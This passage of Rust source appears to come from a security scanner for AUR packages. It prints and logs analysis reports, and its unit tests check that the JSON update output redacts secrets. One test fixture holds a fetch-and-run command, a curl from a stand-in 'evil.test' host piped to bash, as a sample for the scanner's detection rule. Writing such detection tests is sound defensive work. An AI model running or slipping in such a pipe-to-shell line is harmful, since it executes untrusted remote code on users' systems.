fn print_update_json_error(message: &str) -> anyhow::Result<()> {
    println!(
        "{}",
        serde_json::to_string_pretty(&update_json_error_document(message))?
    );
    Ok(())
}

fn print_report(
    report: &lar_lib::security::AnalysisReport,
    version: &str,
    json: bool,
    pkg: Option<&aur::AurPackage>,
) -> anyhow::Result<()> {
    if json {
        // D6(1): `--json` serializes a REDACTED copy, exactly as human
        // output redacts excerpt/url — one redaction policy, no raw
        // machine-output split.
        println!(
            "{}",
            serde_json::to_string_pretty(&lar_lib::security::redacted_report(report))?
        );
        return Ok(());
    }
    println!("Package: {}", report.package);
    println!("Version: {version}");
    // Rank 8 trust signals (human output only; JSON report unchanged):
    // maintainer/(orphaned), votes, popularity, and age when known.
    // Age is shown regardless of the min-release-age knob (D3).
    if let Some(info) = pkg {
        for line in lar_lib::reputation::trust_lines(info, lar_lib::reputation::now_unix()) {
            println!("{line}");
        }
    }
    println!(
        "Verdict: {:?} — {}",
        report.verdict,
        report.verdict.subtitle()
    );
    println!("Score: {} (ordering only)", report.score);
    println!(
        "Staged-set hash (for --hash override): {}",
        report.input_hash
    );
    for f in &report.findings {
        println!(
            "  [{}] {:?} {} @ {} — {}",
            f.rule_id,
            f.severity,
            f.title,
            f.span,
            redact(&f.excerpt)
        );
        if let Some(u) = &f.url {
            println!("       url: {}", redact(u));
        }
        println!("       why: {}", f.why);
        println!("       fix: {}", f.recommendation);
    }
    Ok(())
}

/// Effective backend label for audit events: `bwrap`/`direct` from the
/// resolved backend, falling back to the raw configured string when
/// resolution fails (forensic value only — the build itself fails
/// closed on an unknown backend at its own resolution site).
fn backend_label(cfg: &Config) -> String {
    match lar_lib::sandbox::Backend::from_config(&cfg.build) {
        Ok(lar_lib::sandbox::Backend::Bwrap) => "bwrap".to_owned(),
        Ok(lar_lib::sandbox::Backend::Direct) => "direct".to_owned(),
        Err(_) => cfg.build.backend.clone(),
    }
}

/// Gate/inspect-time event: carries `input_hash`, `rules_version`, and
/// `backend`; build/install outcomes stay `None` here (the build path
/// writes its single outcome event through the `build_or_install`
/// wrapper once the outcome is known).
fn log_report(
    pkg: &str,
    ver: &str,
    report: &lar_lib::security::AnalysisReport,
    backend: &str,
    override_scope: Option<String>,
) {
    let rules: Vec<String> = report.findings.iter().map(|f| f.rule_id.clone()).collect();
    let mut ev = SecurityEvent::new(
        pkg,
        ver,
        &format!("{:?}", report.verdict),
        &rules,
        report.score,
    )
    .with_input_hash(report.input_hash.clone())
    .with_rules_version(lar_lib::rules::RULES_VERSION)
    .with_backend(backend);
    ev.override_scope = override_scope;
    ev.append();
}

fn confirm(prompt: &str) -> bool {
    use std::io::Write as _;
    eprint!("{prompt}");
    let _ = std::io::stderr().flush();
    let mut line = String::new();
    std::io::stdin().read_line(&mut line).unwrap_or(0);
    matches!(line.trim().to_lowercase().as_str(), "y" | "yes")
}

#[cfg(test)]
#[allow(
    clippy::unwrap_used,
    clippy::expect_used,
    reason = "test fixtures are valid by construction"
)]
mod tests {
    use super::*;
    use lar_lib::security::{Action, Confidence, Finding, Severity};

    fn finding_with_token() -> Finding {
        Finding {
            rule_id: "LAR-NET-001".to_owned(),
            title: "Remote content piped directly to shell".to_owned(),
            severity: Severity::Critical,
            confidence: Confidence::Confirmed,
            action: Action::Block,
            span: "PKGBUILD:build():5".to_owned(),
            excerpt: "curl https://evil.test/x.sh?token=probe123 | bash".to_owned(),
            url: Some("https://evil.test/x.sh?token=probe123".to_owned()),
            why: "pipe to shell".to_owned(),
            recommendation: "vendor it".to_owned(),
            static_detection: true,
        }
    }

    #[test]
    fn update_json_document_maps_outcomes_counts_and_redacts_report() {
        let mut summary = aur::BatchUpdateSummary::default();
        summary.record(aur::BatchPackageResult::new(
            "good",
            "1.0-1",
            "2.0-1",
            aur::BatchOutcomeKind::Installed,
            "",
        ));
        summary.record(aur::BatchPackageResult::new(
            "skipme",
            "1.0-1",
            "2.0-1",
            aur::BatchOutcomeKind::Skipped,
            "declined at prompt",
        ));
        summary.record(aur::BatchPackageResult::new(
            "same-vcs",
            "1.0-1",
            "2.0-1",
            aur::BatchOutcomeKind::VcsUnchanged,
            "abc1234",
        ));
        summary.record(aur::BatchPackageResult::new(
            "bad",
            "1.0-1",
            "2.0-1",
            aur::BatchOutcomeKind::Failed,
            "failed token=probe123",
        ));
        summary.record(aur::BatchPackageResult::new(
            "down",
            "2.0-1",
            "1.0-1",
            aur::BatchOutcomeKind::DowngradeShaped,
            "downgrade-shaped; not updating",
        ));
        let report =
            lar_lib::security::AnalysisReport::decide("good", vec![finding_with_token()], "abc123");
        let reports = vec![("good".to_owned(), report)];

        let doc = update_json_document(&summary, &reports);
        let text = serde_json::to_string(&doc).unwrap();
        assert!(
            !text.contains("probe123"),
            "document must redact report and detail secrets:\n{text}"
        );

        let results = doc["results"].as_array().unwrap();
        assert_eq!(results.len(), 5);
        let by_name = |name: &str| {
            results
                .iter()
                .find(|r| r["package"] == name)
                .unwrap_or_else(|| panic!("result for {name}"))
        };
        assert_eq!(by_name("good")["outcome"], "installed");
        assert_eq!(by_name("good")["installed_version"], "1.0-1");
        assert_eq!(by_name("good")["available_version"], "2.0-1");
        assert_eq!(by_name("skipme")["outcome"], "skipped");
        assert_eq!(by_name("same-vcs")["outcome"], "vcs-unchanged");
        assert_eq!(by_name("bad")["outcome"], "failed");
        assert_eq!(
            by_name("bad")["detail"],
            "failed token=[redacted]",
            "detail is redacted like excerpts"
        );
        assert_eq!(by_name("down")["outcome"], "downgrade-shaped");

        // Report present (redacted) only where one was captured.
        let good_report = &by_name("good")["report"];
        assert_eq!(good_report["package"], "good");
        assert_eq!(good_report["findings"][0]["rule_id"], "LAR-NET-001");
        assert!(
            !by_name("same-vcs")["report"].is_object(),
            "vcs-unchanged carries no report"
        );
        assert!(
            !by_name("down")["report"].is_object(),
            "downgrade-shaped carries no report"
        );

        // Counts mirror BatchUpdateSummary accounting (skipped
        // includes the unchanged-VCS entry).
        assert_eq!(doc["summary"]["updated"], 1);
        assert_eq!(doc["summary"]["skipped"], 2);
        assert_eq!(doc["summary"]["failed"], 1);
        assert_eq!(doc["summary"]["downgrades"], 1);
        assert_eq!(doc["summary"]["total"], 5);
    }

    #[test]
    fn update_json_error_document_is_empty_results_zeros_plus_error() {
        // F6 early-error shape: same batch document, empty results,
        // zeroed summary, one top-level error naming the cause.
        let doc = update_json_error_document("pacman -Qm failed");
        assert_eq!(doc["results"].as_array().unwrap().len(), 0);
        assert_eq!(doc["summary"]["updated"], 0);
        assert_eq!(doc["summary"]["skipped"], 0);
        assert_eq!(doc["summary"]["failed"], 0);
        assert_eq!(doc["summary"]["downgrades"], 0);
        assert_eq!(doc["summary"]["total"], 0);
        assert_eq!(doc["error"], "pacman -Qm failed");
        // Serializes as exactly one JSON value.
        let text = serde_json::to_string(&doc).unwrap();
        let parsed: serde_json::Value = serde_json::from_str(&text).unwrap();
        assert_eq!(parsed, doc);
    }

    #[test]
    fn update_json_document_empty_summary_is_one_empty_document() {
        let doc = update_json_document(&aur::BatchUpdateSummary::default(), &[]);
        assert_eq!(doc["results"].as_array().unwrap().len(), 0);
        assert_eq!(doc["summary"]["updated"], 0);
        assert_eq!(doc["summary"]["skipped"], 0);
        assert_eq!(doc["summary"]["failed"], 0);
        assert_eq!(doc["summary"]["downgrades"], 0);
        assert_eq!(doc["summary"]["total"], 0);
    }
}
